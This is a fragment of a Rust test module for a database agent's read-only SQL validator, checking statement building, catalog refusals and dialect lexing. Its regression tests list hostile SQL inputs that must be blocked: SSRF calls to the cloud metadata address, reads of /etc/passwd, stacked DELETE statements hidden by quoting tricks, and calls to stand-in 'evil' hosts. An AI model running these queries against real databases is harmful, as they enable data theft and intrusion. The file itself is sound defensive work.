        wide.table_name = "wide".to_string();
        wide.column_name = Some("anything".to_string());
        assert_eq!(check_refusal(&wide, &catalog, false), None);
        let mut missing = check(ROW_COUNT);
        missing.table_name = "nope".to_string();
        assert!(check_refusal(&missing, &catalog, false).is_some());
        assert_eq!(
            check_refusal(&check(CUSTOM_SQL), &catalog, false).as_deref(),
            Some(CUSTOM_SQL_OFF_REFUSAL)
        );
    }

    #[test]
    fn mysql_statements_all_check_types_refusals_and_freshness_are_covered(
    ) -> Result<(), DatabaseAgentRefusal> {
        let pg = DatabaseAgentEngine::Postgresql;
        let my = DatabaseAgentEngine::Mysql;
        assert!(mysql_tables_sql().contains("information_schema.TABLES"));
        assert!(mysql_counters_sql().contains("performance_schema.table_io_waits_summary_by_table"));
        assert!(mysql_columns_sql().contains("information_schema.COLUMNS"));
        assert!(mysql_view_lineage_sql().contains("information_schema.VIEW_TABLE_USAGE"));
        assert!(postgres_view_lineage_sql_default().contains("pg_catalog"));
        assert!(quote_identifier(pg, "").is_err());
        assert!(quote_identifier(pg, "a\0b").is_err());
        assert_eq!(table_reference(pg, "", "orders")?, "\"orders\"");
        assert_eq!(table_reference(my, "", "orders")?, "`orders`");
        assert_eq!(js_number_text(f64::NAN), "NaN");
        assert_eq!(js_number_text(f64::INFINITY), "Infinity");
        assert_eq!(js_number_text(f64::NEG_INFINITY), "-Infinity");
        assert_eq!(js_number_text(12.5), "12.5");

        // All aggregate check types + MySQL format mismatch + invalid percent + orphan + segmented.
        for ty in [
            DUPLICATE_PERCENT,
            DISTINCT_COUNT,
            MINIMUM,
            MAXIMUM,
            AVERAGE,
            SUM,
        ] {
            let built = build_check_statement(my, &check(ty), false)?;
            assert!(built.sql.contains("`public`.`orders`"));
        }
        let mut fmt_my = check(FORMAT_MISMATCH_PERCENT);
        fmt_my.pattern = Some("^[0-9]+$".to_string());
        let built_fmt = build_check_statement(my, &fmt_my, false)?;
        assert!(built_fmt.sql.contains("NOT REGEXP ?"));

        // Refusals for missing column / empty accepted values / empty pattern / unknown type / orphan missing ref.
        let mut no_col = check(NULL_PERCENT);
        no_col.column_name = None;
        assert!(build_check_statement(pg, &no_col, false).is_err());
        assert!(build_check_statement(pg, &check(INVALID_PERCENT), false).is_err());
        assert!(build_check_statement(pg, &check(FORMAT_MISMATCH_PERCENT), false).is_err());
        assert!(build_check_statement(pg, &check("Not A Check"), false).is_err());
        assert!(build_check_statement(pg, &check(ORPHAN_COUNT), false).is_err());

        // Segmented orphan count + segmented custom sql.
        let mut orphan = check(ORPHAN_COUNT);
        orphan.column_name = Some("customer_id".to_string());
        orphan.segment_column = Some("region".to_string());
        orphan.reference_schema_name = Some("public".to_string());
        orphan.reference_table_name = Some("customers".to_string());
        orphan.reference_column_name = Some("id".to_string());
        let built_orphan = build_check_statement(pg, &orphan, false)?;
        assert!(built_orphan.is_segmented);
        assert!(built_orphan.sql.contains("GROUP BY checked.\"region\""));

        let mut custom = check(CUSTOM_SQL);
        custom.custom_sql = Some("SELECT region, COUNT(*) FROM orders GROUP BY region".to_string());
        custom.segment_column = Some("region".to_string());
        assert!(build_check_statement(pg, &custom, true)?.is_segmented);

        // Freshness statement and refusals.
        assert!(
            build_freshness_statement(my, "app", "orders", "updated_at")?
                .contains("MAX(`updated_at`)")
        );
        let mut catalog = DatabaseAgentCatalog::new();
        catalog.insert(
            catalog_key("", "orders"),
            Some(
                ["customer_id".to_string(), "region".to_string()]
                    .into_iter()
                    .collect(),
            ),
        );
        catalog.insert(
            catalog_key("public", "customers"),
            Some(["id".to_string()].into_iter().collect()),
        );
        let mut orphan_no_ref = check(ORPHAN_COUNT);
        orphan_no_ref.schema_name = String::new();
        orphan_no_ref.column_name = Some("customer_id".to_string());
        assert!(check_refusal(&orphan_no_ref, &catalog, false).is_some());
        orphan_no_ref.reference_schema_name = Some("public".to_string());
        orphan_no_ref.reference_table_name = Some("missing_ref".to_string());
        orphan_no_ref.reference_column_name = Some("id".to_string());
        assert!(check_refusal(&orphan_no_ref, &catalog, false).is_some());
        orphan_no_ref.reference_table_name = Some("customers".to_string());
        orphan_no_ref.reference_column_name = Some("missing_col".to_string());
        assert!(check_refusal(&orphan_no_ref, &catalog, false).is_some());
        orphan_no_ref.reference_column_name = Some("id".to_string());
        assert_eq!(check_refusal(&orphan_no_ref, &catalog, false), None);

        let fresh_missing_table = DatabaseAgentFreshnessRead {
            table_key: "nope".to_string(),
            schema_name: String::new(),
            table_name: "nope".to_string(),
            column_name: "updated_at".to_string(),
        };
        assert!(freshness_refusal(&fresh_missing_table, &catalog).is_some());
        let fresh_missing_col = DatabaseAgentFreshnessRead {
            table_key: "orders".to_string(),
            schema_name: String::new(),
            table_name: "orders".to_string(),
            column_name: "updated_at".to_string(),
        };
        assert!(freshness_refusal(&fresh_missing_col, &catalog).is_some());
        let fresh_ok = DatabaseAgentFreshnessRead {
            table_key: "orders".to_string(),
            schema_name: String::new(),
            table_name: "orders".to_string(),
            column_name: "region".to_string(),
        };
        assert_eq!(freshness_refusal(&fresh_ok, &catalog), None);

        // Extra SQL dialect lexing edge cases (doubled quotes, block comments, dollar tags, brackets, too-long query).
        let strip =
            |sql| strip_sql_comments_and_literals_for_dialect(sql, SqlReadOnlyDialect::Generic);
        assert!(strip("SELECT 'it''s' /* ok */ FROM t").is_ok());
        assert!(strip("SELECT /* unclosed").is_err());
        assert!(strip("SELECT [unclosed FROM t").is_err());
        assert!(strip("SELECT ['unclosed] FROM t").is_err());
        assert!(strip("SELECT [a -- b] FROM t").is_err());
        assert!(strip("SELECT [a $tag$ b] FROM t").is_err());
        assert!(
            check_custom_sql_for_dialect("SELECT $ FROM t", SqlReadOnlyDialect::Postgres).is_ok()
        );
        assert!(
            check_custom_sql_for_dialect("SELECT $tag FROM t", SqlReadOnlyDialect::Postgres)
                .is_ok()
        );
        assert!(
            check_custom_sql_for_dialect("SELECT $a-b$ FROM t", SqlReadOnlyDialect::Postgres)
                .is_ok()
        );
        let too_long = format!(
            "SELECT '{}'",
            "a".repeat(DATABASE_AGENT_MAX_CUSTOM_SQL_LENGTH + 1)
        );
        assert!(check_custom_sql(&too_long).is_err());

        // Dialect mapping from engine strings and DatabaseAgentEngine.
        assert_eq!(
            SqlReadOnlyDialect::from_engine("postgresql"),
            SqlReadOnlyDialect::Postgres
        );
        assert_eq!(
            SqlReadOnlyDialect::from_engine("mariadb"),
            SqlReadOnlyDialect::MySql
        );
        assert_eq!(
            SqlReadOnlyDialect::from_engine("clickhouse"),
            SqlReadOnlyDialect::ClickHouse
        );
        assert_eq!(
            SqlReadOnlyDialect::from_engine("mssql"),
            SqlReadOnlyDialect::MsSql
        );
        assert_eq!(
            SqlReadOnlyDialect::from_engine("oracle"),
            SqlReadOnlyDialect::Oracle
        );
        assert_eq!(
            SqlReadOnlyDialect::from_engine("snowflake"),
            SqlReadOnlyDialect::Generic
        );
        assert_eq!(
            SqlReadOnlyDialect::from(DatabaseAgentEngine::Mysql),
            SqlReadOnlyDialect::MySql
        );
        assert!(strip("SELECT /* outer /* inner */ */ 1").is_err());

        // Round 2 regression tests (R2-DB-001..R2-DB-005):
        // 1) Backtick backslash-escape parity flip & hex escapes inside backticks.
        for evil in [
            "SELECT `a\\``) AS x; DELETE FROM t WHERE 1=1; SELECT * FROM (SELECT 1 -- `",
            "SELECT * FROM `\\x75rl`('http://169.254.169.254/')",
        ] {
            assert!(
                check_custom_sql_for_dialect(evil, SqlReadOnlyDialect::ClickHouse).is_err(),
                "expected ClickHouse backtick backslash bypass blocked: {evil}"
            );
            assert!(
                check_custom_sql_for_dialect(evil, SqlReadOnlyDialect::Generic).is_err(),
                "expected Generic backtick backslash bypass blocked: {evil}"
            );
        }
        // 2) ClickHouse quoted/dotted inline SETTINGS and expanded external table functions.
        for ch_blocked in [
            "SELECT 1 SETTINGS \"max_execution_time\" = 0",
            "SELECT 1 SETTINGS `max_execution_time` = 0",
            "SELECT 1 SETTINGS custom.flag = 1",
            "SELECT * FROM urlCluster('default', 'http://169.254.169.254/')",
            "SELECT * FROM fileCluster('default', '/etc/passwd')",
            "SELECT * FROM sqlite('/tmp/a.db', 't')",
            "SELECT * FROM mongodb('127.0.0.1:27017', 'db', 'c', 'u', 'p')",
            "SELECT * FROM redis('127.0.0.1:6379', 'k')",
            "SELECT * FROM executablePool('cat', 'TabSeparated', 's String')",
            "SELECT * FROM icebergS3('https://bucket/t')",
            "SELECT * FROM deltaLake('https://bucket/t')",
        ] {
            assert!(
                check_custom_sql_for_dialect(ch_blocked, SqlReadOnlyDialect::ClickHouse).is_err(),
                "expected ClickHouse query blocked: {ch_blocked}"
            );
        }
        // 3) Forbidden PG/MySQL/MSSQL/Oracle/Databricks/Snowflake functions & MSSQL [...] unquoting.
        for fn_blocked in [
            (
                "SELECT pg_read_file('/etc/passwd')",
                SqlReadOnlyDialect::Postgres,
            ),
            (
                "SELECT U&\"pg_read_file\"('/etc/passwd')",
                SqlReadOnlyDialect::Postgres,
            ),
            (
                "SELECT dblink_exec('host=127.0.0.1', 'DELETE FROM t')",
                SqlReadOnlyDialect::Postgres,
            ),
            ("SELECT LOAD_FILE('/etc/passwd')", SqlReadOnlyDialect::MySql),
            (
                "SELECT * FROM sys.[fn_get_audit_file]('\\\\evil\\s\\*', DEFAULT, DEFAULT)",
                SqlReadOnlyDialect::MsSql,
            ),
            (
                "SELECT * FROM sys.[dm_os_file_exists]('C:\\Windows\\win.ini')",
                SqlReadOnlyDialect::MsSql,
            ),
            (
                "SELECT UTL_HTTP.REQUEST('http://169.254.169.254/') FROM DUAL",
                SqlReadOnlyDialect::Oracle,
            ),
            (
                "SELECT SYSTEM$CANCEL_QUERY('abc')",
                SqlReadOnlyDialect::Generic,
            ),
            (
                "SELECT * FROM read_files('/mnt/secrets')",
                SqlReadOnlyDialect::Generic,
            ),
            (
                "SELECT * FROM \"\\x75rl\"('http://169.254.169.254/', RawBLOB)",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT * FROM \"\\u0075rl\"('http://169.254.169.254/', RawBLOB)",
                SqlReadOnlyDialect::Generic,
            ),
            (
                "SELECT * FROM gcsCluster('c', 'https://storage.googleapis.com/b/f')",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT SYS.URIFACTORY.GETURI('http://169.254.169.254/').GETCLOB() FROM DUAL",
                SqlReadOnlyDialect::Oracle,
            ),
            (
                "SELECT * FROM sys.fn_get_audit_file_v2('https://evil/', DEFAULT, DEFAULT, DEFAULT, DEFAULT)",
                SqlReadOnlyDialect::MsSql,
            ),
            (
                "SELECT * FROM EXTERNAL_QUERY('conn', 'DELETE FROM t')",
                SqlReadOnlyDialect::Generic,
            ),
            (
                "SELECT pg_advisory_lock(1)",
                SqlReadOnlyDialect::Postgres,
            ),
            // R4-DATA-003: optimizer hint comment bypasses
            (
                "SELECT /*+ SET_VAR(max_execution_time=0) */ 1",
                SqlReadOnlyDialect::MySql,
            ),
            // R4-DATA-004: ClickHouse cluster/loop/fuzz/throwIf table functions
            (
                "SELECT * FROM deltaLakeS3Cluster('c', 'https://s3.amazonaws.com/b/p')",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT * FROM icebergCluster('c', 'https://s3.amazonaws.com/b/p')",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT * FROM loop(numbers(1))",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT * FROM fuzzQuery('SELECT 1')",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT throwIf(1, 'Cannot modify setting in readonly mode', 164)",
                SqlReadOnlyDialect::ClickHouse,
            ),
            // R4-DATA-006: quoted Oracle SSRF package identifiers
            (
                "SELECT \"URIFACTORY\".GETURI('http://169.254.169.254/').GETCLOB() FROM DUAL",
                SqlReadOnlyDialect::Oracle,
            ),
            (
                "SELECT \"APEX_WEB_SERVICE\".MAKE_REST_REQUEST('http://169.254.169.254/') FROM DUAL",
                SqlReadOnlyDialect::Oracle,
            ),
            // R5-DATA-001: ClickHouse `//` line comments and digit-starting heredoc tags ($1$...$1$)
            (
                "SELECT 1 // '\nUNION ALL SELECT * FROM url($$http://169.254.169.254/$$) // '",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT $1$'$1$, (SELECT * FROM file($$/etc/passwd$$)) -- '",
                SqlReadOnlyDialect::ClickHouse,
            ),
            (
                "SELECT $1$'$1$, (SELECT * FROM url($$http://169.254.169.254/$$)) -- '",
                SqlReadOnlyDialect::Generic,
            ),
        ] {
            assert!(
                check_custom_sql_for_dialect(fn_blocked.0, fn_blocked.1).is_err(),
                "expected forbidden function blocked: {}",
                fn_blocked.0
            );
        }
        // 4) T-SQL semicolon-free statement starters (R2-DB-005).
        for tsql in [
            "SELECT 1 DISABLE TRIGGER ALL ON DATABASE",
            "SELECT 1 ENABLE TRIGGER ALL ON DATABASE",
            "SELECT 1 SEND ON CONVERSATION @h MESSAGE TYPE [m]",
            "SELECT 1 RECEIVE TOP(1) * FROM q",
            "SELECT 1 MOVE CONVERSATION @h TO @g",
            "SELECT 1 GET CONVERSATION GROUP @g FROM q",
            "SELECT 1 THROW 51000, 'err', 1",
        ] {
            assert!(
                check_custom_sql_for_dialect(tsql, SqlReadOnlyDialect::MsSql).is_err(),
                "expected T-SQL stacked statement blocked: {tsql}"
            );
        }
        Ok(())
    }
}
